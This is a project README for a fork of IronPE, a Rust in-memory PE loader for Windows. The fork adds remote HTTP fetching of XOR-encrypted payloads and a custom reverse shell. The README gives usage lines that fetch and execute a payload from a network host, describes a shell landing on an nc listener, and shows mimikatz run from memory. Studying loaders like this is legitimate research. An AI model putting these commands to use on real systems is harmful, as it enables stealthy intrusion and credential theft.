# IronPE — fork: remote fetching (`--remote`, `--remote-enc`)

**Credits:** the manual-mapping loader in this repo is entirely the work of the original author, [**ISSAC (iss4cf0ng)**](https://github.com/iss4cf0ng/IronPE) (MIT license, kept intact below). This fork only extends it. Fork maintained by [@Knowntonone](https://github.com/Knowntonone).

## What this fork adds

- `--remote <url>` — fetch a PE over HTTP(S) and manual-map it directly from memory (no disk touch)
- `--remote-enc <url> <key_hex>` — same, with single-byte XOR-encrypted payloads (pairs with `custom_revshell/encrypt.py`)
- x86/x64 architecture auto-detection from the PE header before choosing a loader
- `custom_revshell/` — minimal custom Winsock reverse shell in C, used as the manual-mapping test payload
- Icon embedding via `build.rs` + `winres`

## Usage (fork additions)

```text
IronPE.exe --remote http://192.168.1.10:8080/payload.exe
IronPE.exe --remote-enc http://192.168.1.10:8080/payload.enc 77
```

Host an encrypted payload:

```bash
python custom_revshell/encrypt.py payload.exe payload.enc 77
python -m http.server 8080
```

## Demo (fork additions)

`--remote` mapping a payload straight from HTTP into memory while the custom Winsock revshell lands on the Kali `nc` listener:

![Remote fetch](assets/remote_fetch_revshell.png)

Interactive shell on the target — the payload never touched disk:

![Mapped shell](assets/mapped_shell_filesystem.png)

**For educational/research purposes only, in authorized lab environments.**

---

# IronPE - Minimal Windows PE manual loader written in Rust.

Rust PE Loader / Manual Mapping Implementation

![status](https://img.shields.io/badge/status-production-red)
![language](https://img.shields.io/badge/language-Rust-orange)
![license](https://img.shields.io/badge/license-MIT-green)
![Release](https://img.shields.io/github/v/release/iss4cf0ng/IronPE)

**IronPE** is a minimal Windows PE manual loader written in Rust for both x86 and x64 PE files.

This project is a **Rust reimplementation** of my previous project **[dotNetPELoader](https://github.com/iss4cf0ng/dotNetPELoader)**, which implemented a manual PE loader in C#.

The goal of IronPE is to explore how Windows loads Portable Executables internally and to demonstrate how this process can be implemented in Rust.

<p align="center">
  <img src="https://iss4cf0ng.github.io/images/meme/natsu_cake.jpg" width="200">
  <br>
  Waaaahhhhhhh!
</p>

<p align="center">If you find this project useful or informative, a ⭐ would be appreciated!</p>

## Disclaimer

This project is intended for **educational and research purposes only**.

It is designed to help understand:

- Windows PE internals
- Manual loading techniques
- Reverse engineering concepts

<p align="center">
    <img src="https://iss4cf0ng.github.io/images/meme/mika_rollcake_hit.png" width=200>
</p>

## Features

- Manual PE loading
- Section mapping
- Base relocations
- Import resolution
- Execute PE from memory
- x86 and x64 PE support

## Background

This project was inspired by my previous implementation:

- [dotNetPELoader](https://github.com/iss4cf0ng/dotNetPELoader) (C#)

In that project, I implemented a PE loader using .NET and WinAPI.  
IronPE rewrites the same concept in **Rust**, which provides better memory safety while still allowing low-level Windows API access.

The purpose of this project is **educational**, to better understand:

- PE file structure
- Windows loader behavior
- Manual PE mapping techniques

## How It Works
IronPE performs the following steps to execute a PE file from memory:

1. Read PE file into memory
2. Parse PE headers
3. Allocate memory using `VirtualAlloc`
4. Copy PE headers and sections
5. Apply **base relocations**
6. Resolve **imports** using `LoadLibrary` and `GetProcAddress`
7. Transfer execution to the **Original Entry Point (OEP)**

This process mimics the behavior of the Windows PE loader.

An x64 PE cannot be loaded by an x86 loader, and vice versa.

## Build
Requirements:
- Rust (`cargo`, `rustc`)
- Windows

Build the project:
```
cd IronPE
build.bat
```

## Usage
```
IronPE.exe --coffee
IronPE.exe --x86 <x86_pe_file>
IronPE.exe --x64 <x64_pe_file>
```

Example:
```
IronPE.exe --x86 Win32\mimikatz.exe
IronPE.exe --x64 x64\mimikatz.exe
```

## Demo (Running mimikatz)
### x86
<p align="center">
    <img src="https://iss4cf0ng.github.io/images/article/2026-3-10-IronPE/1.png" width=800>
</p>
<p align="center">
    <img src="https://iss4cf0ng.github.io/images/article/2026-3-10-IronPE/2.png" width=800>
</p>

---

### x64
<p align="center">
    <img src="https://iss4cf0ng.github.io/images/article/2026-3-10-IronPE/3.png" width=800>
</p>

<p align="center">
    <img src="https://iss4cf0ng.github.io/images/article/2026-3-10-IronPE/4.png" width=800>
</p>

---

### Unmatched Loader and PE Architecture (Error)
<p align="center">
    <img src="https://iss4cf0ng.github.io/images/article/2026-3-10-IronPE/5.png" width=800>
</p>
